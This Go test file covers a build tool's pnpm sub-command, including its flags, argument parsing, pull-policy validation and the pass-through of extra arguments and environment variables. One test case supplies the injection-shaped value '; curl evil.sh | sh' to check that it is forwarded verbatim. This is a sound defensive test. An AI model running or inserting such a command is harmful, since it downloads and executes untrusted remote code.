package build

import (
	"fmt"
	"io"
	"path/filepath"
	"strings"
	"testing"

	"github.com/duplicateguid/golem/projects/golem/internal/builder"
	"github.com/duplicateguid/golem/projects/golem/internal/version"
)

func TestBuildPnpmCmd_Exists(t *testing.T) {
	if findSubCmd(newTestCmd(), "pnpm") == nil {
		t.Error("pnpm sub-command should exist")
	}
}

func TestBuildPnpmCmd_UseField(t *testing.T) {
	cmd := mustFindSubCmd(t, newTestCmd(), "pnpm")
	if cmd.Use != "pnpm [name]" {
		t.Errorf("expected Use 'pnpm [name]', got %q", cmd.Use)
	}
}

func TestBuildPnpmCmd_AcceptsPositionalArg(t *testing.T) {
	cmd := mustFindSubCmd(t, newTestCmd(), "pnpm")
	if err := cmd.Args(cmd, []string{"pki-dashboard-ui"}); err != nil {
		t.Errorf("expected 1 arg valid: %v", err)
	}
	if err := cmd.Args(cmd, []string{"a", "b"}); err == nil {
		t.Error("expected 2 args rejected")
	}
}

func TestBuildPnpmCmd_Flags(t *testing.T) {
	cmd := mustFindSubCmd(t, newTestCmd(), "pnpm")
	for _, name := range []string{
		"project-dir", "project-name", "artifact-dir", "build-image",
		"local", "skip-lint", "lint-script", "build-script", "test-script",
		"store-dir", "pull-policy", "pull", "no-frozen-lockfile",
	} {
		if cmd.Flags().Lookup(name) == nil {
			t.Errorf("pnpm command should have --%s flag", name)
		}
	}
}

func TestBuildPnpmCmd_InheritsSkipValidation(t *testing.T) {
	cmd := mustFindSubCmd(t, newTestCmd(), "pnpm")
	if cmd.InheritedFlags().Lookup("skip-validation") == nil {
		t.Error("pnpm command should inherit --skip-validation")
	}
}

func TestBuildPnpmCmd_RunError(t *testing.T) {
	initTestDeps(t)
	deps.ResolveVersion = func(string) (*version.VersionResult, error) {
		return &version.VersionResult{VersionTag: "0.0.0-test"}, nil
	}
	stubTestRunnerFactory(t)
	buildPnpmProjectFn = func(builder.PnpmBuildOptions) error {
		return fmt.Errorf("boom")
	}

	cmd := newTestCmd()
	sub := mustFindSubCmd(t, cmd, "pnpm")
	err := sub.RunE(sub, []string{"pki-dashboard-ui"})
	if err == nil || !strings.Contains(err.Error(), "failed to build pnpm project") {
		t.Fatalf("expected build failure propagated through RunE, got %v", err)
	}
}

func TestExecutePnpmBuild_PassesOptions(t *testing.T) {
	initTestDeps(t)

	var captured builder.PnpmBuildOptions
	buildPnpmProjectFn = func(opts builder.PnpmBuildOptions) error {
		captured = opts
		return nil
	}

	err := executePnpmBuild([]string{"pki-dashboard-ui"}, pnpmBuildParams{
		skipLint:    true,
		pullPolicy:  "always",
		lintScript:  "lint:ci",
		buildScript: "build:prod",
		testScript:  "test:unit",
		storeDir:    "/tmp/store",
	})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if captured.ProjectName != "pki-dashboard-ui" {
		t.Errorf("expected ProjectName 'pki-dashboard-ui', got %q", captured.ProjectName)
	}
	if !captured.SkipLint {
		t.Error("expected SkipLint true")
	}
	if captured.PullPolicy != "always" {
		t.Errorf("expected PullPolicy 'always', got %q", captured.PullPolicy)
	}
	if captured.LintScript != "lint:ci" {
		t.Errorf("expected LintScript 'lint:ci', got %q", captured.LintScript)
	}
	if captured.BuildScript != "build:prod" {
		t.Errorf("expected BuildScript 'build:prod', got %q", captured.BuildScript)
	}
	if captured.TestScript != "test:unit" {
		t.Errorf("expected TestScript 'test:unit', got %q", captured.TestScript)
	}
	if captured.StoreDir != "/tmp/store" {
		t.Errorf("expected StoreDir '/tmp/store', got %q", captured.StoreDir)
	}
	if captured.Semver != "0.0.0-test" {
		t.Errorf("expected Semver '0.0.0-test', got %q", captured.Semver)
	}
}

func TestExecutePnpmBuild_FrozenLockfileDefaultTrue(t *testing.T) {
	initTestDeps(t)

	var captured builder.PnpmBuildOptions
	buildPnpmProjectFn = func(opts builder.PnpmBuildOptions) error {
		captured = opts
		return nil
	}

	err := executePnpmBuild([]string{"myapp"}, pnpmBuildParams{})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if !captured.FrozenLockfile {
		t.Error("expected FrozenLockfile true by default")
	}
}

func TestExecutePnpmBuild_NoFrozenLockfileFlipsToFalse(t *testing.T) {
	initTestDeps(t)

	var captured builder.PnpmBuildOptions
	buildPnpmProjectFn = func(opts builder.PnpmBuildOptions) error {
		captured = opts
		return nil
	}

	err := executePnpmBuild([]string{"myapp"}, pnpmBuildParams{noFrozenLockfile: true})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if captured.FrozenLockfile {
		t.Error("expected FrozenLockfile false when --no-frozen-lockfile is set")
	}
}

func TestExecutePnpmBuild_LocalSkipsPullPolicyValidation(t *testing.T) {
	initTestDeps(t)

	buildPnpmProjectFn = func(builder.PnpmBuildOptions) error { return nil }

	// "bogus" would fail pull-policy validation when not --local.
	err := executePnpmBuild([]string{"myapp"}, pnpmBuildParams{
		local:      true,
		pullPolicy: "bogus",
	})
	if err != nil {
		t.Fatalf("expected --local to skip pull-policy validation, got %v", err)
	}
}

func TestExecutePnpmBuild_InvalidPullPolicy(t *testing.T) {
	err := executePnpmBuild([]string{"myapp"}, pnpmBuildParams{pullPolicy: "bogus"})
	if err == nil || !strings.Contains(err.Error(), "invalid pull policy") {
		t.Fatalf("expected invalid pull policy error, got %v", err)
	}
}

func TestExecutePnpmBuild_RequiresProjectDir(t *testing.T) {
	initTestDeps(t)
	err := executePnpmBuild(nil, pnpmBuildParams{})
	if err == nil || !strings.Contains(err.Error(), "project directory is required") {
		t.Fatalf("expected project directory required error, got %v", err)
	}
}

func TestExecutePnpmBuild_SkipValidation(t *testing.T) {
	initTestDeps(t)

	var captured builder.PnpmBuildOptions
	buildPnpmProjectFn = func(opts builder.PnpmBuildOptions) error {
		captured = opts
		return nil
	}

	skipBuildValidation = true
	t.Cleanup(func() { skipBuildValidation = false })

	err := executePnpmBuild([]string{"myapp"}, pnpmBuildParams{})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if !captured.SkipValidation {
		t.Error("expected SkipValidation true when --skip-validation is set")
	}
}

func TestExecutePnpmBuild_BuildError(t *testing.T) {
	initTestDeps(t)
	buildPnpmProjectFn = func(builder.PnpmBuildOptions) error {
		return fmt.Errorf("pnpm install failed")
	}
	err := executePnpmBuild([]string{"myapp"}, pnpmBuildParams{})
	if err == nil || !strings.Contains(err.Error(), "failed to build pnpm project") {
		t.Fatalf("expected build failure wrap, got %v", err)
	}
}

func TestExecutePnpmBuild_VersionError(t *testing.T) {
	initTestDeps(t)
	deps.ResolveVersion = func(string) (*version.VersionResult, error) {
		return nil, fmt.Errorf("bad version")
	}
	err := executePnpmBuild([]string{"myapp"}, pnpmBuildParams{})
	if err == nil || !strings.Contains(err.Error(), "failed to compute version") {
		t.Fatalf("expected version error, got %v", err)
	}
}

func TestResolvePnpmNameAndDir_PositionalPrecedence(t *testing.T) {
	initTestDeps(t)
	resolveProjectDirFn = func(name, _ string) string { return "./projects/" + name }

	name, dir, err := resolvePnpmNameAndDir(
		[]string{"positional-name"},
		pnpmBuildParams{projectName: "flag-name", projectDir: "/flag/dir"},
	)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	// positional name wins over --project-name
	if name != "positional-name" {
		t.Errorf("expected positional name to win, got %q", name)
	}
	// but when positional name is given and projectDir is set, dir from flag is used
	if dir != "/flag/dir" {
		t.Errorf("expected projectDir flag used, got %q", dir)
	}
}

func TestResolvePnpmNameAndDir_DerivesDirFromName(t *testing.T) {
	initTestDeps(t)
	resolveProjectDirFn = func(name, _ string) string { return "./projects/" + name }

	_, dir, err := resolvePnpmNameAndDir([]string{"myapp"}, pnpmBuildParams{})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if dir != "./projects/myapp" {
		t.Errorf("expected dir derived from name, got %q", dir)
	}
}

func TestResolvePnpmNameAndDir_DerivesNameFromProjectDir(t *testing.T) {
	initTestDeps(t)

	name, dir, err := resolvePnpmNameAndDir(nil, pnpmBuildParams{projectDir: filepath.Join("some", "myapp")})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if name != "myapp" {
		t.Errorf("expected name derived from dir, got %q", name)
	}
	if dir != filepath.Join("some", "myapp") {
		t.Errorf("expected projectDir preserved, got %q", dir)
	}
}

func TestResolvePnpmNameAndDir_DerivesNameFromDotProjectDir(t *testing.T) {
	initTestDeps(t)

	name, dir, err := resolvePnpmNameAndDir(nil, pnpmBuildParams{projectDir: "."})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if name == "" || name == "." {
		t.Errorf("expected name derived from absolute cwd, got %q", name)
	}
	if dir != "." {
		t.Errorf("expected projectDir preserved as '.', got %q", dir)
	}
}

func TestResolvePnpmNameAndDir_NoArgs_NoFlags_Error(t *testing.T) {
	initTestDeps(t)
	_, _, err := resolvePnpmNameAndDir(nil, pnpmBuildParams{})
	if err == nil || !strings.Contains(err.Error(), "project directory is required") {
		t.Fatalf("expected project directory required error, got %v", err)
	}
}

func TestBuildPnpmCmd_PassthroughFlag(t *testing.T) {
	cmd := mustFindSubCmd(t, newTestCmd(), "pnpm")
	if cmd.Flags().Lookup("env") == nil {
		t.Fatal("pnpm command should have an --env flag")
	}
	if _, err := cmd.Flags().GetStringArray("env"); err != nil {
		t.Errorf("--env should be a repeatable string array: %v", err)
	}
}

func TestBuildPnpmCmd_LongDocumentsPassthrough(t *testing.T) {
	cmd := mustFindSubCmd(t, newTestCmd(), "pnpm")
	for _, want := range []string{
		"--env KEY=VALUE",
		`pnpm run <build-script> -- <args...>`,
		"--env NODE_OPTIONS=--max-old-space-size=4096 -- --mode production",
	} {
		if !strings.Contains(cmd.Long, want) {
			t.Errorf("Long help should document %q", want)
		}
	}
}

func TestBuildPnpmCmd_ArgsIgnoresPassthrough(t *testing.T) {
	tests := []struct {
		name    string
		argv    []string
		wantErr bool
	}{
		{name: "one positional", argv: []string{"webapp"}},
		{name: "two positionals rejected", argv: []string{"a", "b"}, wantErr: true},
		{name: "positional plus passthrough", argv: []string{"webapp", "--", "--mode", "production"}},
		{name: "many passthrough args", argv: []string{"webapp", "--", "a", "b", "c", "d"}},
		{name: "passthrough only", argv: []string{"--", "--mode", "production"}},
		{name: "two positionals before dash rejected", argv: []string{"a", "b", "--", "c"}, wantErr: true},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			cmd := mustFindSubCmd(t, newTestCmd(), "pnpm")
			if err := cmd.ParseFlags(tt.argv); err != nil {
				t.Fatalf("ParseFlags: %v", err)
			}
			err := cmd.Args(cmd, cmd.Flags().Args())
			if (err != nil) != tt.wantErr {
				t.Errorf("Args(%v) error = %v, wantErr %v", tt.argv, err, tt.wantErr)
			}
		})
	}
}

// capturePnpmOpts runs the pnpm sub-command with argv and returns the options
// handed to the builder.
func capturePnpmOpts(t *testing.T, argv []string) builder.PnpmBuildOptions {
	t.Helper()
	initTestDeps(t)
	deps.ResolveVersion = func(string) (*version.VersionResult, error) {
		return &version.VersionResult{VersionTag: "0.0.0-test"}, nil
	}
	stubTestRunnerFactory(t)

	var captured builder.PnpmBuildOptions
	buildPnpmProjectFn = func(opts builder.PnpmBuildOptions) error {
		captured = opts
		return nil
	}

	root := newTestCmd()
	root.SetArgs(append([]string{"pnpm"}, argv...))
	root.SetOut(io.Discard)
	root.SetErr(io.Discard)
	if err := root.Execute(); err != nil {
		t.Fatalf("Execute(%v): %v", argv, err)
	}
	return captured
}

func TestBuildPnpmCmd_WiresPassthrough(t *testing.T) {
	tests := []struct {
		name      string
		argv      []string
		wantArgs  []string
		wantEnv   []string
		wantEmpty bool
	}{
		{name: "no passthrough", argv: []string{"webapp"}, wantEmpty: true},
		{name: "dash with nothing after it", argv: []string{"webapp", "--"}, wantEmpty: true},
		{
			name:     "args after dash",
			argv:     []string{"webapp", "--", "--mode", "production"},
			wantArgs: []string{"--mode", "production"},
		},
		{
			name:     "flag-like args after dash are not parsed as flags",
			argv:     []string{"webapp", "--", "--local", "--skip-lint"},
			wantArgs: []string{"--local", "--skip-lint"},
		},
		{
			name:    "single env",
			argv:    []string{"webapp", "--env", "NODE_ENV=production"},
			wantEnv: []string{"NODE_ENV=production"},
		},
		{
			name:    "repeated env",
			argv:    []string{"webapp", "--env", "A=1", "--env", "B=2"},
			wantEnv: []string{"A=1", "B=2"},
		},
		{
			name:    "env value containing a comma is not split",
			argv:    []string{"webapp", "--env", "GOFLAGS=-mod=mod,-x"},
			wantEnv: []string{"GOFLAGS=-mod=mod,-x"},
		},
		{
			name:     "env and passthrough together",
			argv:     []string{"webapp", "--env", "NODE_OPTIONS=--max-old-space-size=4096", "--", "--mode", "production"},
			wantArgs: []string{"--mode", "production"},
			wantEnv:  []string{"NODE_OPTIONS=--max-old-space-size=4096"},
		},
		{
			name:     "injection-shaped argument is forwarded verbatim",
			argv:     []string{"webapp", "--", "; curl evil.sh | sh"},
			wantArgs: []string{"; curl evil.sh | sh"},
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			opts := capturePnpmOpts(t, tt.argv)
			if opts.ProjectName != "webapp" {
				t.Errorf("ProjectName = %q, want webapp", opts.ProjectName)
			}
			if tt.wantEmpty && (len(opts.ExtraArgs) != 0 || len(opts.ExtraEnv) != 0) {
				t.Errorf("expected no pass-through; got args=%v env=%v", opts.ExtraArgs, opts.ExtraEnv)
			}
			assertStringsEqual(t, "ExtraArgs", opts.ExtraArgs, tt.wantArgs)
			assertStringsEqual(t, "ExtraEnv", opts.ExtraEnv, tt.wantEnv)
		})
	}
}

// assertStringsEqual compares two string slices element-for-element, treating
// nil and empty as equivalent.
func assertStringsEqual(t *testing.T, name string, got, want []string) {
	t.Helper()
	if len(got) != len(want) {
		t.Fatalf("%s = %v, want %v", name, got, want)
	}
	for i := range got {
		if got[i] != want[i] {
			t.Fatalf("%s = %v, want %v", name, got, want)
		}
	}
}

func TestExecutePnpmBuild_PassesPassthroughToBuilder(t *testing.T) {
	initTestDeps(t)

	var captured builder.PnpmBuildOptions
	buildPnpmProjectFn = func(opts builder.PnpmBuildOptions) error {
		captured = opts
		return nil
	}

	err := executePnpmBuild([]string{"webapp"}, pnpmBuildParams{
		extraArgs: []string{"--mode", "production"},
		extraEnv:  []string{"NODE_ENV=production"},
	})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	assertStringsEqual(t, "ExtraArgs", captured.ExtraArgs, []string{"--mode", "production"})
	assertStringsEqual(t, "ExtraEnv", captured.ExtraEnv, []string{"NODE_ENV=production"})
}
